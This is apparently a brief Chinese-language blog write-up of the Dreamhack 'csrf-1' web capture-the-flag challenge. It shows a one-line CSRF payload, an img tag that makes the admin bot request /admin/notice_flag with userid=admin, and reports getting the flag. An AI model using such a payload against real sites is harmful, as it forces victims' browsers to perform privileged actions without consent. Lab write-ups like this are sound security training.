---
title: "csrf-1"
pubDate: 2025-02-20T08:00:00+08:00
description: "Dreamhack"
parentPost: "dreamhack"
isDraft: false
tags: ["Dreamhack", "Web"]
category: "Practice"
---

這次是會檢查透過 bot 進入到 `/admin/notice_flag` 頁面的參數有沒有包含 userid = "admin"

```javascript
<img src="/admin/notice_flag?userid=admin">
```

得到 flag

![flag](../../../assets/images/blog/dreamhack/csrf/image.png)
